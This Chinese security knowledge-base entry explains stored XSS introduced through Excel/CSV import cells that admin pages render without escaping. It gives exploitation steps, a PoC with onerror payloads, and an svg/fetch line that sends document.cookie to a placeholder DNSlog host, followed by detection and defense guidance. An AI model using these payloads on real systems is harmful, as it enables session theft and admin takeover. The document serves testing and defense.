---
id: web-generic-xss-excel-import-cell-stored
title: Excel 导入单元格未清洗：提取字段落入前台/后台列表渲染形成存储型 XSS
type: scenario
domain: web
path: web/generic/xss
technique: excel-import-cell-stored-xss
tags:
- xss
- stored
- excel
- import
- upload
- admin
cve: []
severity: medium
confidence: high
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V915
  verified_at: '2026-11-17T17:37:43+08:00'
  notes: 已对照原文与图片07/08核对：Excel模板单元格<img src=x onerror=alert('xss1')>与<img src=x onerror=alert(document.cookie)>、导入后列表弹窗xss1及cookie(BIGipServer...; JSESSIONID=...)与原文截图一致。dedup报告无duplicate，与CSV公式注入为不同机制。未验证点：未实机复现
url: /docs/web/generic/xss/web-generic-xss-excel-import-cell-stored/
draft: false
kb_aliases:
- Excel 导入 XSS
- 表格导入存储型 XSS
- xlsx 单元格 XSS
- 题库导入 XSS
---

## 一句话结论

系统提供 Excel/CSV 导入功能（题库、名单、商品等）并把单元格内容存库后在前台或后台列表展示时，攻击者可在表格单元格中写入 `<img src=x onerror=alert(document.cookie)>`，导入完成后任何查看该数据的用户（常见是管理员/教师）浏览器都会执行脚本，形成绕过参数级 XSS 过滤的存储型 XSS。

## 原理

- **导入链路是独立的信任边界**：导入请求是 multipart 文件上传，业务参数过滤器/WAF 通常只检查 URL 参数与表单字段，不解析 xlsx/xls/csv 内容；单元格值以「业务数据」身份进入数据库，之后被当作可信数据渲染。
- **数据最终仍汇入 HTML**：解析库（Apache POI、EasyExcel 等）只负责取值，不做安全处理；展示页把导入的题目概述、选项、姓名等字段直接拼进 HTML 表格或详情页，`<img onerror>` 被浏览器执行。整个链路上没有任何一环对「导入的文本」做 HTML 编码。
- **为什么选择低权限账号投递**：导入权限可能开放给普通业务用户，而数据展示页常由管理员审核/查看，恶意数据持久化后每次打开页面都触发，属于典型的「低权限打高权限」存储型盲打。
- **与 CSV 公式注入的区别**：公式注入（`=cmd|...`）针对的是用 Excel 打开导出文件时的 DDE/公式执行；本场景是导入的文本内容在 Web 页面渲染时执行 HTML/JS，不需要受害者用 Excel 打开任何文件。
- **所有被提取字段都是入口**：题目编号、描述、选项、姓名、备注等任一最终上屏的列都可承载 payload；多列拼接场景下 payload 可能被拆散，需要选择单独成列的字段。

## 触发条件

- 系统提供 Excel/CSV 导入功能，且导入的数据会在 Web 页面展示（前台列表、后台审核、统计报表）。
- 展示页未对数据库内容做 HTML 编码（模板未转义、`innerHTML` 渲染、富文本组件原样输出）。
- 攻击者账号具备导入权限（低权限即可）；展示页有更高权限用户访问。
- 页面无严格 CSP 阻止内联事件处理器。

## 利用步骤

1. 下载导入模板，观察哪些列会被展示（如题目概述、选项、备注）。
2. 在会被单独展示的单元格写入 `<img src=x onerror=alert(document.cookie)>` 或 `<svg onload=fetch('//dnslog/'+document.cookie)>`，其余列填正常数据以通过格式校验。
3. 通过导入功能上传该表格，确认返回「导入成功」。
4. 打开导入数据的列表/审核页，触发弹窗；若当前账号看不到，则等管理员查看（存储型盲打），可用 DNSlog/外部平台确认触发与外带。
5. 将 payload 换成窃取 Cookie、以管理员身份创建账号或调用后台接口的脚本。

## PoC

表格内容（两列示意）：

```text
题号        题目描述
1          <img src=x onerror=alert('xss1')>
2          <img src=x onerror=alert(document.cookie)>
```

导入后在展示页渲染为：

```html
<td>1</td><td><img src=x onerror=alert('xss1')></td>
```

浏览器加载列表页即执行；若 Cookie 非 HttpOnly，可读取到 `BIGipServer...; JSESSIONID=...` 等内容并外带。

## 变体与关联

- 变体（CSV 导入）：CSV 解析更简单，逗号/引号转义不当还可能拆列或注入额外列，payload 同样原样入库。
- 变体（导入错误回显）：导入失败时把单元格原文拼进错误提示，形成反射型即时触发。
- 变体（其他批量数据入口）：批量粘贴、API 同步、第三方数据源导入同理，根因都是「批量数据被当作可信内容渲染」。
- 关联（后台存储型盲打）：[[web-generic-xss-admin-blind-stored-registration]]；字段型存储 XSS 如 [[web-generic-xss-spring-rbac-user-dept-name-stored]]。
- 边界：展示层统一转义时不成立；导入内容被二次清洗（白名单字符）时可能被剥离；富文本字段若已有 DOMPurify 仍需检查版本与 mXSS。

## 检测与防御

- 检测：导入含 HTML 标签的单元格，观察展示页是否原样输出；代码审计关注导入解析结果到模板渲染的链路，以及模板是否启用自动转义。
- 防御：输出侧统一 HTML 编码（模板自动转义、`textContent`）；导入侧对纯文本字段做字符白名单/标签剥离（注意不要只做黑名单）；展示富文本时使用可靠净化库并保持版本更新。
- 加固：CSP 限制内联脚本与外部脚本源；对导入数据来源与权限做审计，限制普通用户可导入的字段范围。
